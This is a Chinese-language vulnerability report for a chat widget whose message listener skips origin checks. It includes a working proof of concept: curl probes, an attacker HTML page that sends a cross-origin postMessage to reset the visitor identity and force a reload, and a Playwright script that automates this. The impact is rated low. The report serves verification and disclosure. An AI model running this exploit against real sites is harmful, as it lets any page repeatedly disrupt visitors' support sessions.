# WG-chat /wgchat/ 客服组件跨源消息未校验 origin → 访客身份重置 + 强制重载

## 1. 漏洞点（静态）

入口：`GET https://<TARGET>/wgchat/?uiMode=mobile`（200，无 `X-Frame-Options`、无 `Content-Security-Policy`，可被任意站点 popup/iframe 打开）。

页面加载 `main-<hash>.js`（本例 main-D3bR2Qtx.js，偏移 2741059；常量 sIe 位于偏移 362268）：

```js
const u = c => {
  ((c?.data)?.type) === sIe && (
    i(),                                        // resetVisitors()
    s({uid:'', visitorUid:'', nickname:'', avatar:'', type:$v}),
    window.location.reload()
  )
};
window.addEventListener('message', u);
```

`u` 全程没有 `c.origin` 比较，也没有校验消息发起窗口是否等于 `window.opener` / `window.parent`。
`i()` 即把 localStorage `chat@visitor_store` 的 `currentVisitor` / `anonymousVisitor` 置空，
`chat@visitor_access_token` 不在此处清除。

判据（30 秒）：
```bash
curl -sD- -o /dev/null 'https://<TARGET>/wgchat/?uiMode=mobile'   # 200 + 无 XFO/CSP
curl -s 'https://<TARGET>/wgchat/' | grep -o '/wgchat/assets/main-[^"]*\.js'
curl -s 'https://<TARGET>/wgchat/assets/main-<hash>.js' | grep -o 'RESET_ANONYMOUS_VISITOR'
# 人工确认 u 函数体内无 e.origin 比较、无 opener/parent 校验
```

## 2. 前置条件

- 目标 `/wgchat/` 可被第三方页面 window.open 或 iframe 引入（无 XFO、无 CSP frame-ancestors、无 COOP=same-origin；有 COOP 时只能用 iframe）。
- 验证者页面可为任意源（实测 `http://127.0.0.1:<port>/attacker.html`）。
- 无需登录、无需受害者交互（headless 下需 `--disable-popup-blocking`）。

## 3. 验证页 attacker.html

```html
<!doctype html><meta charset="utf-8"><title>attacker</title>
<script>
window.__w = null;
window.__open = () => (window.__w = window.open(
  'https://<TARGET>/wgchat/?uiMode=mobile', 'tgt', 'width=420,height=760'), !!window.__w);
window.__seed = () => {
  const w = window.__w;
  w.localStorage.setItem('chat@visitor_store', 'ARTEX_MARK');
  w.localStorage.setItem('chat@visitor_access_token', 'ARTEX_CHATTOKEN');
  w.__mark = 'M2';
  return true;
};
window.__fire = () => { window.__w.postMessage({type:'RESET_ANONYMOUS_VISITOR'}, '*'); return 'ok'; };
</script>
```

## 4. Playwright 验证脚本（节选）

```python
import json, threading, time, http.server, pprint
from playwright.sync_api import sync_playwright

TARGET = 'https://<TARGET>/wgchat/?uiMode=mobile'

class H(http.server.SimpleHTTPRequestHandler):          # 提供 attacker.html
    def log_message(self, *a): pass
srv = http.server.ThreadingHTTPServer(('127.0.0.1', 18083), H)
threading.Thread(target=srv.serve_forever, daemon=True).start()

SNAP = """() => ({
  mark: window.__mark ?? null,
  vs: localStorage.getItem('chat@visitor_store'),
  tk: localStorage.getItem('chat@visitor_access_token')
})"""

with sync_playwright() as p:
    br = p.chromium.launch(headless=True, chromium_sandbox=False,
        args=['--no-sandbox','--disable-popup-blocking','--disable-dev-shm-usage'])
    ctx = br.new_context(ignore_https_errors=True)
    atk = ctx.new_page()
    atk.goto('http://127.0.0.1:18083/attacker.html', wait_until='domcontentloaded')

    nav = {'n': 0}
    with ctx.expect_page(timeout=30000) as pi:
        atk.evaluate("() => window.__open()")
    tgt = pi.value
    tgt.on('framenavigated', lambda f: nav.__setitem__('n', nav['n'] + 1) if f == tgt.main_frame else None)
    tgt.wait_for_load_state('domcontentloaded', timeout=45000)
    time.sleep(10)                       # 等启动包挂上 message 监听

    atk.evaluate("() => window.__seed()")
    before = tgt.evaluate(SNAP)
    nav_before = nav['n']

    atk.evaluate("() => window.__fire()")   # 跨源 postMessage
    time.sleep(4)
    after = tgt.evaluate(SNAP)

    pprint.pprint({'before': before, 'after': after,
                   'nav_delta': nav['n'] - nav_before})
    br.close()
srv.shutdown()
```

## 5. 判据（必须看到现象）

1. `nav_delta == 1`：popup 主动重载。
2. `after['mark'] is None`：`window.location.reload()` 真的执行了。
3. `after['vs']` 变成：
   ```json
   {"state":{"currentVisitor":{"uid":"","visitorUid":"", "...":"..."},
             "anonymousVisitor":{"...":"..."},"version":0}}
   ```
4. `after['tk']` 与 `before['tk']` 相同 —— 只重置访客身份，未清 access token。
5. 同源对照：在 popup 自己页面里 postMessage 同一条消息，现象应一致（证明与源无关）。
6. 阴性对照：发 `{type:'NOT_A_REAL_TYPE'}` 应无任何变化。

## 6. 观测不一致（别当否定证据）

`run_probe3.py`（iframe 形态）中包装 addEventListener 记录到跨源父页发来的消息确实进入两个监听器
（`fired=["RESET_ANONYMOUS_VISITOR","RESET_ANONYMOUS_VISITOR"]`）且无异常，但该次 iframe 形态下
`window.location.reload()` 未落地（mark 保留）。iframe 形态差异未定，标为观测不一致而非漏洞不成立；
取证与结论以 popup 形态的复现为准。

## 7. 失败常见原因

- popup 被拦截：headless 加 `--disable-popup-blocking`；真实浏览器需一次用户点击。
- COOP=same-origin：opener 为 null，改 iframe + `iframe.contentWindow.postMessage(...,'*')`。
- 发得太早：React 启动包尚未挂监听，等 8–12s 或轮询 localStorage 出现 chat@visitor_store 再发。
- data 形态不对：对象 / JSON 字符串各试一次。
- 只看"文件里出现过 origin"就判安全：本条监听函数体内完全没有 origin / 发起窗口判断，需逐行确认。

## 8. 影响边界

跨源访客身份重置 + 聊天组件强制重载：客服会话与访客身份绑定被打断、可无限次反复触发；
`chat@visitor_access_token` 不受影响，无数据外泄。定级 low。